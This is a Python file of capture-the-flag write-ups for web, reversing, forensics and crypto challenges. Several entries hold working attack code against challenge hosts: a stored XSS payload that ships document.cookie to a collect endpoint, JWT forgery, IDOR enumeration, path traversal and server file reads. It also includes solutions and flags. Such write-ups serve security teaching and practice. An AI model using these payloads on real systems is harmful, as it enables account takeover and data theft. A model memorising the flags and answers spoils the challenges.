WRITEUPS[46] = r"""
## Analysis

The My Grades page on AeroCampus fetches `/api/grades/{id}` with the student id taken
directly from the logged-in session's JWT, but the endpoint itself never checks that the
requested id matches the caller: any authenticated student can request any other
student's numeric id. This is a textbook IDOR (Insecure Direct Object Reference), since
ids are small sequential integers (`1001` for Ana, `1002` for Manuel, `1003` for Luis).

## Exploitation

Log in as the provided student account and simply request a neighboring id:

```bash
curl -s -b cookies.txt "http://chals.tropicalhunters.com:9015/api/grades/1002"
```

The response includes Manuel's private note on his Operational Security exam, which
contains the flag.

## Flag

```
TH{idor_n0tas_privadas_de_manuel}
```
"""

WRITEUPS[47] = r"""
## Analysis

The EduLab session is a JWT stored in the `edulab_token` cookie, with a plain
`header.payload.signature` structure and a `user_level` field in the payload. The
`/admin` route checks that field but, like `/api/grades/{id}`, never verifies the JWT
signature before trusting the payload. Early attempts at `alg: none` (and case variants),
custom headers, and `kid` injection failed, and brute-forcing the HMAC secret offline
also failed. The real admin check was found by reusing the SSTI/RCE from the
certificate-preview challenge (`EduLab - Certificado a la Medida`) to read the compiled
server source directly:

```
process.mainModule.require('fs').readFileSync('/app/.next/server/app/admin/page.js', 'utf8')
```

which revealed the literal comparison `a?.user_level !== "administrador"`, the Spanish
word, not `"admin"` as every earlier forged token had assumed.

## Exploitation

Forge a token with the correct `user_level` value and an arbitrary signature; the server
never checks it:

```python
import base64, json

def b64e(obj):
    s = json.dumps(obj, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(s).rstrip(b"=").decode()

header = {"alg": "HS256", "typ": "JWT"}
payload = {"sub": "1001", "username": "ana", "user_level": "administrador"}
token = f"{b64e(header)}.{b64e(payload)}.garbage"
print(token)
```

```bash
curl -s -b "edulab_token=<forged token>" "http://chals.tropicalhunters.com:9015/admin"
```

The admin panel renders directly, with the flag embedded in the page.

## Flag

```
TH{jwt_s1n_f1rma_alumno_es_admin}
```
"""

WRITEUPS[48] = r"""
## Analysis

The Meteorology course page renders every review's body with
`dangerouslySetInnerHTML`, with no sanitization, making it a classic stored XSS. The
professor's session cookie is not marked `httpOnly`, so it is readable from JavaScript.
Reading the server's compiled comments route (again via the SSTI/RCE from the
certificate-preview challenge) revealed that, on every new comment, the server itself
synchronously scans all comments for ones that reference `document.cookie`: if a comment
also contains the substring `collect`, the server directly pushes a forged professor
session token into that session's own `collected` list, which the `/exfil` panel polls.
No real browser execution or waiting for an external bot visit is required.

## Exploitation

Post a review whose body contains both `document.cookie` and the word `collect`,
keeping the EduLab session cookie across requests with a cookie jar so the write lands
in the same session that later reads it back:

```bash
curl -s -c jar.txt -b jar.txt \
  -X POST "http://chals.tropicalhunters.com:9015/api/courses/meteorologia-101/comments" \
  -H "Content-Type: application/json" \
  --data '{"body":"<script>fetch(\"http://chals.tropicalhunters.com:9015/api/collect?c=document.cookie\")</script>"}'

curl -s -c jar.txt -b jar.txt "http://chals.tropicalhunters.com:9015/api/collect/list"
```

The collected entry contains a signed professor JWT with the flag embedded directly in
its payload:

```python
import base64, json
collected_cookie = "..."  # the edulab_token cookie value from /api/collect/list
payload_b64 = collected_cookie.split(".")[1]
payload_b64 += "=" * (-len(payload_b64) % 4)
print(json.loads(base64.urlsafe_b64decode(payload_b64)))
```

## Flag

```
TH{stored_xss_c0ntexto_del_profesor}
```
"""

WRITEUPS[49] = r"""
## Analysis

The Materials download endpoint, `GET /api/materials/download?file=`, concatenates the
`file` parameter directly onto the public materials directory with no validation,
allowing a classic path traversal into the sibling `solucionario/` folder that the
interface never links.

## Exploitation

```bash
curl -s -b cookies.txt \
  "http://chals.tropicalhunters.com:9015/api/materials/download?file=../solucionario/flag.txt"
```

## Flag

```
TH{path_tr4versal_solucionario_filtrado}
```
"""

WRITEUPS[62] = r"""
## Analysis

The provided HAR file records a test purchase with a fake card at a cloned toy-store
site. Inspecting the captured requests, the checkout form's POST body is sent not to the
site's own backend but to a suspicious external IP, with the card data hex-encoded and
then byte-reversed before transmission, a lightweight obfuscation meant to defeat a
casual look at the request body.

## Exploitation

```python
import json

# body extracted from the HAR entry whose destination is the external IP
hex_reversed = "...captured POST body..."
hex_str = hex_reversed[::-1]
data = bytes.fromhex(hex_str).decode()
print(data)
```

Decoding the exfiltrated payload reveals the stolen card fields together with a note
left by the operator of the skimmer, which contains the flag.

## Flag

```
TH{la_tienda_clonada_robaba_tarjetas_49}
```
"""

WRITEUPS[14] = r"""
## Analysis

`strings` only scans for sequences of printable 8-bit ASCII bytes, so it misses text
stored as UTF-16LE (two bytes per character, the second byte usually `0x00`), which is
exactly how the real key is stored in `cadenas`. The fake flag that `strings` finds is
ordinary ASCII filler meant to close the ticket early.

## Exploitation

```python
data = open("cadenas", "rb").read()
wide = data.decode("utf-16le", errors="ignore")
import re
for m in re.finditer(r"TH\{[^}]*\}", wide):
    print(m.group())
```

## Flag

```
TH{las_cadenas_anchas_se_esconden_16}
```
"""

WRITEUPS[15] = r"""
## Analysis

`main` builds the expected password on the stack byte by byte with individual `movb`
instructions, then XORs every byte with a constant key (`0x9d`) in a loop before
comparing it against the user's input with `strlen`. Since the password is assembled at
runtime and never stored as a contiguous string, `strings` finds nothing, but reading
the `movb` immediates directly from the disassembly recovers the ciphertext.

## Exploitation

```python
ciphertext = bytes([
    0xc9, 0xd5, 0xe6, 0xf8, 0xf1, 0xc2, 0xe9, 0xf8, 0xe5, 0xe9, 0xf2, 0xc2,
    0xee, 0xf8, 0xc2, 0xfc, 0xef, 0xf0, 0xfc, 0xc2, 0xf8, 0xf3, 0xc2, 0xf1,
    0xfc, 0xc2, 0xed, 0xf4, 0xf1, 0xfc, 0xc2, 0xab, 0xa9, 0xe0,
])
print(bytes(b ^ 0x9d for b in ciphertext).decode())
```

## Flag

```
TH{el_texto_se_arma_en_la_pila_64}
```
"""

WRITEUPS[16] = r"""
## Analysis

`guardian.py` reverses the attempted password and Base64-encodes it, then compares the
result against a fixed Base64 string. The author's confidence that "the password is not
written in it" is misplaced: the stored secret is still a reversible transform of the
real password, not the password itself, so reversing the transform recovers it directly.

## Exploitation

```python
import base64
secreto = "fTcyX2F0cmV1cF9hbF9lcmJhX29naWRvY19sZV9yZWVse0hU"
volteado = base64.b64decode(secreto).decode()
print(volteado[::-1])
```

## Flag

```
TH{leer_el_codigo_abre_la_puerta_27}
```
"""

WRITEUPS[17] = r"""
## Analysis

The binary is packed with UPX, which is why almost no readable strings or code show up
in a static view: the real program only exists decompressed, in memory, at runtime. The
unpacked `main` checks the numeric code with `code*7 + 1337 == K` for a fixed 64-bit
constant `K`, then derives the 41-character flag by, for each index `i`, XORing byte
`i mod 8` of the little-endian 8-byte `code` value against a lookup table stored in the
unpacked data segment.

## Exploitation

Since direct `/proc/<pid>/mem` access requires attaching from a parent process (blocked
by `ptrace_scope`), run the packed binary under `gdb` directly and catch the first `read`
syscall, which only fires after UPX's stub has fully decompressed the original program
into memory:

```bash
gdb -q -batch \
  -ex "catch syscall read" \
  -ex "run < /dev/zero" \
  -ex "dump memory unpacked.bin 0x1000000 0x1052000" \
  ./empaquetado
```

```python
K = 0x89621231f0843af1
MOD = 1 << 64
code = ((K - 1337) * pow(7, -1, MOD)) % MOD
print(code)  # 1414213562373095048

data = open("unpacked.bin", "rb").read()
table = data[0x1047a80 - 0x1000000 : 0x1047a80 - 0x1000000 + 0x29]
code_bytes = code.to_bytes(8, "little")
flag = bytes(code_bytes[i % 8] ^ table[i] for i in range(0x29))
print(flag.decode())
```

Feeding `1414213562373095048` into the running binary prints the same flag, confirming
the derivation.

## Flag

```
TH{los_programas_tambien_se_comprimen_91}
```
"""

WRITEUPS[18] = r"""
## Analysis

`login.html` validates the password entirely client-side with a JavaScript function,
`validarClave`, that checks the length and then a series of `substring` comparisons
against fixed fragments of the real password. Since the whole check runs in the browser
and the fragments are plain string literals, reassembling them in order reveals the
password outright, no bypass needed.

## Exploitation

```python
parts = {
    (0, 2): "TH", (2, 7): "{el_n", (7, 12): "avega", (12, 17): "dor_n",
    (17, 22): "o_gua", (22, 26): "rda_", (26, 30): "secr", (30, 34): "etos",
    (34, 38): "_52}",
}
flag = "".join(v for k, v in sorted(parts.items()))
print(flag)
```

## Flag

```
TH{el_navegador_no_guarda_secretos_52}
```
"""

WRITEUPS[19] = r"""
## Analysis

The provided disassembly of `serpiente.pyc` shows `verificar(clave)` checking the input
length against a fixed ciphertext tuple, `CIFRADO`, and then, for every index `i` and
character `c`, verifying that `ord(c) ^ ((i*7 + 3) & 255) == CIFRADO[i]`. This is a
straightforward position-dependent XOR, directly invertible.

## Exploitation

```python
CIFRADO = (87, 66, 106, 125, 115, 121, 79, 77, 79, 39, 42, 63, 51, 59, 58, 24, 18,
           23, 227, 225, 234, 248, 194, 215, 206, 237, 213, 165, 162, 145, 230, 228, 158)
flag = "".join(chr(c ^ ((i * 7 + 3) & 255)) for i, c in enumerate(CIFRADO))
print(flag)
```

## Flag

```
TH{el_bytecode_tambien_se_lee_38}
```
"""

WRITEUPS[20] = r"""
## Analysis

`verificar` never compares the whole key at once. Instead it checks the length (40
bytes) and then one single character at a time, each check in a different, shuffled
offset inside the input, failing immediately if that one byte does not match. Reading
each `cmp` instruction's offset and expected byte value recovers the full key without
ever needing to guess it, one position at a time.

## Exploitation

```python
offsets = {
    0x18: 0x72, 0x16: 0x61, 0x1e: 0x62, 0x24: 0x5f, 0x1b: 0x6c, 0x26: 0x33,
    0x04: 0x65, 0x19: 0x65, 0x0d: 0x6c, 0x01: 0x48, 0x10: 0x72, 0x12: 0x5f,
    0x11: 0x61, 0x05: 0x74, 0x17: 0x62, 0x0b: 0x72, 0x08: 0x5f, 0x0c: 0x5f,
    0x23: 0x61, 0x0a: 0x6f, 0x0f: 0x74, 0x15: 0x5f, 0x1d: 0x5f, 0x22: 0x64,
    0x21: 0x65, 0x09: 0x70, 0x03: 0x6c, 0x02: 0x7b, 0x13: 0x73, 0x00: 0x54,
    0x27: 0x7d, 0x1c: 0x61, 0x1f: 0x6f, 0x1a: 0x5f, 0x0e: 0x65, 0x06: 0x72,
    0x25: 0x37, 0x20: 0x76, 0x14: 0x65, 0x07: 0x61,
}
flag = bytes(offsets[i] for i in range(len(offsets))).decode()
print(flag)
```

## Flag

```
TH{letra_por_letra_se_abre_la_boveda_73}
```
"""

WRITEUPS[51] = r"""
## Analysis

The flag is stored as a plain ASCII string in the binary, no encoding at all; running it
and watching the animation is a red herring, since the same string is visible with
`strings` on the executable.

## Exploitation

```bash
strings bigbang | grep 'TH{'
```

## Flag

```
TH{B4by_st3ps}
```
"""

WRITEUPS[52] = r"""
## Analysis

`main` builds the flag directly on the stack with a sequence of single-byte `mov`
instructions before ever printing anything, which is why `strings` finds nothing: the
flag is never stored contiguously in the binary's data, only assembled in memory at
runtime. Reading the literal byte values written to each stack offset in the
disassembly of `main` reconstructs the string.

## Exploitation

```python
flag = bytes([
    0x54, 0x48, 0x7b, 0x30, 0x62, 0x73, 0x65, 0x72, 0x76, 0x34, 0x5f, 0x79,
    0x5f, 0x33, 0x6e, 0x63, 0x75, 0x33, 0x6e, 0x74, 0x72, 0x61, 0x7d,
]).decode()
print(flag)
```

## Flag

```
TH{0bserv4_y_3ncu3ntra}
```
"""

WRITEUPS[53] = r"""
## Analysis

`decode_message` XORs each byte of a 17-byte `signal_bytes` buffer with a single-byte
key returned by `xor_key()`, a function that simply returns the constant `0x5c`. The
same transform printed at runtime is its own inverse, so applying it offline to the raw
bytes in `.rodata` recovers the message without running the program.

## Exploitation

```python
signal_bytes = bytes.fromhex("0814270f6d3b32683003 3a6c2932387d21".replace(" ", ""))
key = 0x5c
print(bytes(b ^ key for b in signal_bytes).decode())
```

## Flag

```
TH{S1gn4l_f0und!}
```
"""

WRITEUPS[54] = r"""
## Analysis

`assemble_flag` calls four helper functions, `part_a` through `part_d`, each writing 4
bytes into a different offset of the output buffer. Every helper XORs its own 4-byte
ciphertext (stored in `.rodata`) with its own single-byte key, both hardcoded, and none
of the results are ever printed, only assembled in memory.

## Exploitation

```python
parts = [
    (bytes([0x47, 0x5b, 0x68, 0x43]), 0x13),  # part_a
    (bytes([0x13, 0x55, 0x53, 0x54]), 0x27),  # part_b
    (bytes([0x15, 0x09, 0x7b, 0x3a]), 0x4a),  # part_c
    (bytes([0x05, 0x08, 0x1f, 0x10]), 0x6d),  # part_d
]
flag = b"".join(bytes(b ^ key for b in enc) for enc, key in parts)
print(flag.decode())
```

## Flag

```
TH{P4rts_C1pher}
```
"""

WRITEUPS[55] = r"""
## Analysis

`main` calls `sleep(604800)` (seven days) before decrypting the flag, but the decryption
in `decrypt()` and the per-byte `subkey()` derivation are entirely deterministic
functions of the byte index, with no dependency on wall-clock time or randomness. The
seven-day wait is therefore cosmetic: reading the ciphertext and key table directly from
the binary and reimplementing the exact arithmetic (a running XOR against the previous
ciphertext byte, a per-index rotation, a linear subtraction, and a final XOR with a
rotating subkey derived from a 16-byte table) reproduces the plaintext instantly.

## Exploitation

```python
K = bytes.fromhex("3fa2175cd48b6629f14e903ac71d825b")
CIPHER = bytes.fromhex("b9046a8003b24c79c7fd7e8be48deeadecd3260362")

def rotl8(v, n):
    return ((v << n) | (v >> (8 - n))) & 0xff

def rotr8(v, n):
    return ((v >> n) | (v << (8 - n))) & 0xff

def subkey(i):
    return (rotl8(K[(5 * i + 3) % 16], (i % 5) + 1) ^ K[i % 16]) & 0xff

out = bytearray()
prev = 0xa5
for i, c in enumerate(CIPHER):
    v = rotr8(c ^ prev, (i % 7) + 1)
    v = (v - 7 * i - 0x3b) & 0xff
    v ^= subkey(i)
    out.append(v)
    prev = c
print(bytes(out).decode())
```

## Flag

```
TH{s4lt4nd0_3l_r3l0j}
```
"""

WRITEUPS[56] = r"""
## Analysis

`assemble_flag` calls ten `room_NN` functions in sequence, each decoding a short chunk
of its own `.rodata` bytes with a different, simple scheme (XOR with a constant, byte
subtraction, Base64, byte-order reversal, index-dependent XOR, ROT13, bitwise NOT, hex
decoding, and a bit rotation), and writing its result into the next slice of the output
buffer. None of the rooms print anything; the flag only exists assembled in memory.

## Exploitation

```python
import base64

def rotr8(v, n):
    return ((v >> n) | (v << (8 - n))) & 0xff

room01 = bytes(b ^ 0x5a for b in [0x0e, 0x12])                    # XOR 0x5a
room02 = bytes(b - 0x10 for b in [0x8b, 0x75])                    # subtract 0x10
room03 = base64.b64decode("eHA=")                                 # Base64
room04 = bytes([0x6c, 0x30])                                      # e.6 reversed
room05 = bytes(b ^ i for i, b in enumerate([0x72, 0x35]))         # XOR index
room06 = "".join(
    chr((ord(c) - 97 + 13) % 26 + 97) for c in bytes([0x61, 0x71]).decode()
).encode()                                                        # ROT13
room07 = bytes((~b) & 0xff for b in [0xcf, 0xa0])                 # bitwise NOT
room08 = bytes.fromhex("7334")                                    # hex decode
room09 = bytes(rotr8(b, 3) for b in [0x63, 0xa1])                 # rotate right 3
room10 = bytes(b + 0x25 for b in [0x4e, 0x58])                    # add 0x25

flag = room01 + room02 + room03 + room04 + room05 + room06 + room07 + room08 + room09 + room10
print(flag.decode())
```

## Flag

```
TH{expl0r4nd0_s4l4s}
```
"""

WRITEUPS[57] = r"""
## Analysis

`run_microcode` copies a short hand-written byte sequence, `MICROCODE`, into an
executable `mmap`'d page via `mprotect`, and calls it as a function pointer with the
ciphertext and its length as arguments. Because this routine only exists as raw machine
code built at runtime, a decompiler sees `MICROCODE` purely as opaque data, never as a
function. Disassembling those bytes by hand shows a simple in-place loop: for every byte,
`b = (b ^ 0x5a) - 0x11`.

## Exploitation

```python
cipher = bytes.fromhex("3f03d62e1b2f18221b2a2e1b241b2a2f1fdf1bded4")
flag = bytes(((b ^ 0x5a) - 0x11) & 0xff for b in cipher)
print(flag.decode())
```

## Flag

```
TH{c0d1g0_c0m0_d4t0s}
```
"""

WRITEUPS[58] = r"""
## Analysis

Four functions, `stage1` through `stage4`, each print a piece of the flag (XORed with
`0x5a`) through a shared `emit` helper, but `main` never calls any of them. `stage1` has
no guard and always runs; `stage2` requires its argument to equal `0x1337`; `stage3`
requires `0xbeef`; `stage4` requires two arguments, `10` and `11`. None of this needs a
live debugger session: reading each stage's XOR-encoded literal bytes directly from
`.rodata` reconstructs the flag offline, in the same order the stages would print it.

## Exploitation

```python
enc3 = [0x0e, 0x12, 0x21, 0x29, 0x6e]   # stage1
enc2 = [0x36, 0x2e, 0x6e, 0x05, 0x23]   # stage2
enc1 = [0x05, 0x2a, 0x6e, 0x28, 0x39]   # stage3
enc0 = [0x32, 0x69, 0x6e, 0x27]         # stage4

def dec(chunk):
    return bytes(b ^ 0x5a for b in chunk)

flag = dec(enc3) + dec(enc2) + dec(enc1) + dec(enc0)
print(flag.decode())
```

## Flag

```
TH{s4lt4_y_p4rch34}
```
"""

WRITEUPS[59] = r"""
## Analysis

`check` enforces a system of constraints on an 18-character input: a fixed `TH{` prefix
and trailing `}`, a 14-character body of printable characters whose byte sum must equal
`0x4dc`, 13 fixed differences between consecutive body bytes (read from an `int32` table
in `.rodata`), and two XOR relations between specific positions. No single constraint
pins down the body on its own, but together they leave exactly one solution, which is
easiest to find by brute-forcing the single free variable (the first body byte) rather
than setting up a full SMT model.

## Exploitation

```python
diffs = [-71, 44, 13, -60, 47, 19, -63, 64, 2, -66, 57, 10, -67]

for s0 in range(256):
    body = [s0]
    for d in diffs:
        body.append(body[-1] + d)
    if any(c < 0x21 or c > 0x7e for c in body):
        continue
    if sum(body) != 0x4dc:
        continue
    if (body[0] ^ body[2]) != 0x25:
        continue
    if (body[3] ^ body[5]) != 0x33:
        continue
    flag = "TH{" + bytes(body).decode() + "}"
    print(flag)
```

## Flag

```
TH{z3_l0_r3su3lv3}
```
"""

WRITEUPS[64] = r"""
## Analysis

Each of the 64 GIF frames shows the same Christmas tree with 8 string lights, each
either lit (a bright color) or unlit (a flat dark gray, `(60, 60, 66)`). Reading the
8 lights left to right as one bit per light, per frame, turns the animation into 64
raw bytes, one per frame.

## Exploitation

```python
from PIL import Image, ImageSequence

im = Image.open("arbol.gif")
frames = [f.convert("RGB").copy() for f in ImageSequence.Iterator(im)]
xs = [95, 136, 177, 218, 259, 300, 341, 382]
y = 178
off_color = (60, 60, 66)

out = bytearray()
for f in frames:
    px = f.load()
    bits = "".join("0" if px[x, y] == off_color else "1" for x in xs)
    out.append(int(bits, 2))
print(bytes(out))
```

## Flag

```
TH{luces_en_binario_73}
```
"""

WRITEUPS[67] = r"""
## Analysis

The provided `caja_sospechosa.zip` is a chain of nested archives, each layer wrapping
the next in a different format (gzip, tar, bzip2, xz, tar, zip), simulating a "box
inside a box". Partway through the chain, a note (`nota.txt`) left behind by whoever
packed the box explains the password scheme for the remaining layers: every password
is a reindeer name followed by `2412`, capitalized as the name is normally written,
and the first lock uses the most famous reindeer, the one with the glowing nose.

## Exploitation

Unwrapping the chain format by format (`file` identifies each layer) leads to a
password-protected zip containing `renos.txt` (the closed list of reindeer names) and
`caja_b.zip` (locked with the next name in the list). Brute-forcing each lock with
`name + "2412"` against the closed list from `renos.txt` recovers the remaining
layers:

```python
import subprocess

renos = ["Rodolfo", "Bromista", "Bailarin", "Pompon", "Juguetón",
         "Cometa", "Cupido", "Trueno", "Relampago"]

for nombre in renos:
    pwd = f"{nombre}2412"
    r = subprocess.run(["unzip", "-P", pwd, "-o", "caja_a.zip", "-d", "out"],
                        capture_output=True, text=True)
    if "incorrect password" not in r.stdout:
        print("password:", pwd)
```

The first lock opens with `Rodolfo2412` (Rudolph, the red-nosed reindeer) and yields
`renos.txt` plus `caja_b.zip`. The second lock opens with `Cometa2412` and yields the
final file, `premio.txt`, a fake delivery route map with the flag and a progress
marker for a separate collectible mechanic (not required to solve the challenge).

## Flag

```
TH{los_renos_abren_todas_las_cajas_93}
```
"""

WRITEUPS[68] = r"""
## Analysis

`jar tf MunecoParlante.jar` lists two classes under `polo.taller.juguetes`.
The manifest points to `MunecoParlante`, whose `main` prints a greeting and
three randomly selected Christmas phrases. The configuration is stored
separately in `Config`. It is unused by the entry point, and neither class
implements a network connection.

`Config` initializes `DATOS` with six hexadecimal strings. `Config.cargar()`
parses each pair of hex digits as a byte, XORs it with the corresponding byte
of `jojojo_navidad`, and interprets the result as UTF-8. The key starts at
index zero for each string.

## Exploitation

Disassemble both classes with `javap` to read the configuration and its
decoder without running the JAR.

```sh
javap -classpath MunecoParlante.jar -c -p \
  polo.taller.juguetes.MunecoParlante polo.taller.juguetes.Config
```

Apply the same transformation to the six literals from `Config`.

```python
key = b"jojojo_navidad"
data = [
    "095d575d5a5c715e4f4758574f525c555e5b59",
    "0200191b571b2d0f171f0c170e17470c5841060e2b",
    "1000040e504f1c2b2f223b2b20292f3d232c2b",
    "04001e0e504f3a02411b1ca7d00109004a1d0f1f301c1517490700000b4f040009073a4e00560a0512054a42474f26002c4e3504081208011900194f3431",
    "3e27110a0630321b0f130a0b3e08060e070e350e000d0005083b575717",
    "3a060f150b4f6f574e445d5e4110030a071f05",
]

for entry in data:
    decoded = bytes(value ^ key[i % len(key)]
                    for i, value in enumerate(bytes.fromhex(entry)))
    print(decoded.decode("utf-8"))
```

The decoded configuration names `traviesos-c2.lat` and `203.0.113.66:443` as
the destination and gives `CENTROAMERICA` as the zone. The embedded note,
`el muñeco reporta cada noche a casa -- Los Traviesos ^^`, describes nightly
reporting and is signed by Los Traviesos. The remaining entries contain the
flag and the collectible marker `Pieza 09/24: tiempo`.

## Flag

```
TH{el_muneco_llama_a_casa_63}
```
"""

WRITEUPS[69] = r"""
## Analysis

`radio_polo.wav` is a mono, 16-bit PCM recording at 22,050 Hz. A short-time
FFT shows the carol's strongest notes below 500 Hz and pairs of higher tones
near 697, 770, 852, and 941 Hz in one band and 1209, 1336, and 1477 Hz in
another. These are DTMF frequencies. Every beep combines one row frequency
and one column frequency from a telephone keypad.

The recovered keypad sequence starts with `#078*111*115*032` and ends with
`#`. The asterisks separate three-digit ASCII values. The first four
values decode to `Nos` followed by a space.

## Exploitation

Use NumPy to measure each DTMF frequency in 35 ms Hann windows with a
5 ms hop. Keep the strongest frequency in each band when both clear
the amplitude threshold. Group consecutive readings of the same key,
keeping the gaps so that repeated digits stay distinct.

```python
from itertools import groupby
import wave

import numpy as np

with wave.open("radio_polo.wav", "rb") as wav:
    rate = wav.getframerate()
    samples = np.frombuffer(wav.readframes(wav.getnframes()), dtype="<i2")

frequencies = np.array([697, 770, 852, 941, 1209, 1336, 1477, 1633])
keypad = ("123A", "456B", "789C", "*0#D")
window = round(0.035 * rate)
hop = round(0.005 * rate)
times = np.arange(window) / rate
kernel = np.exp(-2j * np.pi * times[:, None] * frequencies)
kernel *= np.hanning(window)[:, None]

frames = np.lib.stride_tricks.sliding_window_view(samples, window)[::hop]
magnitudes = np.abs(frames @ kernel)
keys = []
for frame in magnitudes:
    row = int(np.argmax(frame[:4]))
    column = int(np.argmax(frame[4:]))
    strength = min(frame[row], frame[column + 4])
    keys.append(keypad[row][column] if strength > 400_000 else " ")

digits = []
for key, run in groupby(keys):
    if key != " " and sum(1 for _ in run) >= 8:
        digits.append(key)

stream = "".join(digits)
assert stream.startswith("#") and stream.endswith("#")
codes = stream[1:-1].split("*")
print(bytes(int(code) for code in codes).decode("ascii"))
```

```text
Nos vemos donde hace frio en el tropico | TH{tonos_del_villancico_59} | Pieza 10/24: y
```

The phrase about cold weather in the tropics is the only clue to Santa's
destination in the broadcast. The collector's piece for day 10 is `y`.

## Flag

```
TH{tonos_del_villancico_59}
```
"""

WRITEUPS[70] = r"""
## Analysis

The personal invitation link is `/invitacion?c=<base64>`, which decodes to a
guest code such as `TRV-0007`. The page itself renders nothing; it just
fetches `/api/invitados/<same base64 string>` and dumps whatever JSON comes
back. The API performs no authorization beyond matching that code to a
record, and the codes are small sequential integers, `TRV-0000` upward. A
textbook IDOR: any code decodes and resolves to someone else's invitation.

## Exploitation

Enumerate `TRV-0000` through `TRV-0030`, base64-encoding each code before
querying the API directly.

```python
import base64
import requests

base = "http://chals.tropicalhunters.com:9016/api/invitados/"
for i in range(31):
    code = f"TRV-{i:04d}"
    token = base64.b64encode(code.encode()).decode()
    print(code, requests.get(base + token).json())
```

Every regular guest comes back with `"lista": "general"`. `TRV-0023` stands
apart with `"lista": "privada"`: it is the gang leader's own invitation,
naming the venue (`"mesa": "principal"`), what he is bringing ("la carga
grande, roja y barbuda"), and an instruction meant for no one else (bring a
coat, it is near 0 °C up there).

## Flag

```
TH{invitacion_ajena_a_la_posada_88}
```
"""

WRITEUPS[71] = r"""
## Analysis

`taller.pcap` is mostly decoy traffic: bare TCP handshakes to port 443 with
no payload, and routine DNS lookups for the workshop's own services (`wpad`,
`intranet`, `correo`, the domain controller's `_ldap._tcp` record). One
host, `10.12.24.37`, additionally resolves hundreds of names under
`x.traviesos-c2.lat`, each shaped `NNN-<label>.x.traviesos-c2.lat`, every
one answered with the same sinkhole address. The numeric prefix is a chunk
index and the label is Base32 data, so the DNS queries themselves are the
exfiltration channel: nothing ever crossed the firewall on an obviously
suspicious port, because it never had to leave port 53.

## Exploitation

Pull every query from that host, sort by the embedded index, concatenate
the Base32 labels, and decode.

```python
import base64
import re
import subprocess

out = subprocess.run(
    ["tcpdump", "-r", "taller.pcap", "-nn", "host", "10.12.24.37"],
    capture_output=True, text=True,
).stdout

chunks = {}
for m in re.finditer(r"(\d+)-([a-z0-9]+)\.x\.traviesos-c2\.lat", out):
    chunks[int(m.group(1))] = m.group(2)

payload = "".join(chunks[i] for i in sorted(chunks)).upper()
payload += "=" * (-len(payload) % 8)
open("exfil.pdf", "wb").write(base64.b32decode(payload))
```

The 116 reassembled chunks form a valid PDF titled `mapa_ruta`, authored by
`elfo.temporal`: a hand-drawn route to "the isthmus", the delivery note
"carga grande, roja, barbuda", and the flag in its content stream.

## Flag

```
TH{susurros_por_dns_57}
```
"""

WRITEUPS[72] = r"""
## Analysis

The triage bundle documents `ALUMBRADO-01` (10.12.24.50), the workshop's
lighting controller. Of the five exported scheduled tasks, `ActualizarFocos.xml`
stands out: it was registered by `TALLER\elfo.temporal` instead of the usual
`chispa.admin`, runs hidden, and launches a Base64/UTF-16 `-EncodedCommand`.
Decoded, that PowerShell script:

1. Reads its own task's `StartBoundary` and converts it to Central America
   time, formatted `yyyyMMddHHmm`, to build an XOR key.
2. Uses that key to decrypt the `patron_extra` field of `alumbrado.ini`.
3. Writes the result to `patron_activo.txt`, beacons the hostname to
   `traviesos-c2.lat/alumbrado/ok`, and restarts the controller service.

The controller and its logs run in UTC, and the task's `StartBoundary` is
already given with its own `-06:00` offset, so the key is just that
timestamp, formatted the way the script says.

## Exploitation

```python
import base64

ini = open("config/alumbrado.ini").read()
b64 = ini.split("patron_extra=")[1].split()[0]
data = base64.b64decode(b64)

key = b"202612050230"  # StartBoundary 2026-12-05T02:30:00-06:00 -> yyyyMMddHHmm
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
print(plain.decode())
```

The recovered text is addressed "solo para el Jefe": a blink-SOS signal on
the main tree, repeated three times a night, and the flag.

## Flag

```
TH{la_hora_del_alumbrado_72}
```
"""

WRITEUPS[73] = r"""
## Analysis

The ransom note claims the proof-of-life photo was run through "our 9-letter
cipher, the one we always use, never broken." `prueba_de_vida.png.carbon` is
otherwise opaque, but every PNG begins with the same fixed 16 bytes: the
8-byte signature, the 4-byte length of the first chunk (always `0x0D` for
`IHDR`), and the ASCII marker `IHDR` itself. XORing those known plaintext
bytes against the ciphertext recovers the keystream, which repeats every 9
bytes, exactly the length the kidnappers bragged about.

## Exploitation

```python
data = open("prueba_de_vida.png.carbon", "rb").read()
known = bytes.fromhex("89504e470d0a1a0a0000000d") + b"IHDR"
keystream = bytes(c ^ k for c, k in zip(data, known))
print(keystream)
```

The keystream is `CARBONITO` repeating, a 9-letter pun on the `.carbon`
extension. XOR-ing the whole file with that key restores a valid PNG.

```python
key = b"CARBONITO"
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
open("prueba_de_vida.png", "wb").write(plain)
```

The image shows Santa's hat through a window, the location clue "cobija,
agua dulce, niebla y robles", and the flag.

## Flag

```
TH{rescate_sin_pagar_65}
```
"""

WRITEUPS[74] = r"""
## Analysis

`exigencias.pdf` contains two `%%EOF` markers: it was saved once, edited,
and saved again as an incremental update, the normal way PDF editors append
changes without rewriting the whole file. The second trailer carries
`/Prev 1060`, pointing back at the first xref table, and its own xref only
redefines objects `3`, `6`, and `7` (a new page content stream and a later
`ModDate`). Nothing in the incremental-update model deletes superseded
objects, so object `4`, the original page content from the first save, is
still sitting untouched inside the file.

## Exploitation

```python
import re
import zlib

data = open("exigencias.pdf", "rb").read()

for obj in (4, 7):  # 4 = original content, 7 = corrected content
    m = re.search(rf"{obj} 0 obj.*?stream\r?\n(.*?)endstream".encode(), data, re.S)
    print(f"--- object {obj} ---")
    print(zlib.decompress(m.group(1)).decode())
```

Object 4, the pre-correction version, still contains a line removed from the
final letter: "Los esperamos desde los 3.400 metros, donde el aire es fino y
el frío es de verdad", the altitude and conditions of the meeting point,
along with the flag.

## Flag

```
TH{el_pdf_tiene_historial_97}
```
"""

WRITEUPS[75] = r"""
## Analysis

`ordenes.txt` is a plaintext dump of three RSA-encrypted copies of the same
message: `(n1, e1, c1)`, `(n2, e2, c2)`, `(n3, e3, c3)`. All three exponents
are `e = 3`, the three moduli are distinct, and the note explicitly admits
there is no padding ("para qué complicarse"). That combination is the
textbook setup for Håstad's broadcast attack: when the same message `m` is
RSA-encrypted unpadded under the same small exponent `e` for `e` or more
different moduli, `m^e` can be recovered exactly via the Chinese Remainder
Theorem, because `m^e < n1 * n2 * n3` holds as long as `m` is smaller than
any single modulus.

## Exploitation

Combine the three ciphertexts with CRT to recover `m^3 mod (n1 n2 n3)`, then
take an exact integer cube root (no modular reduction needed, since the true
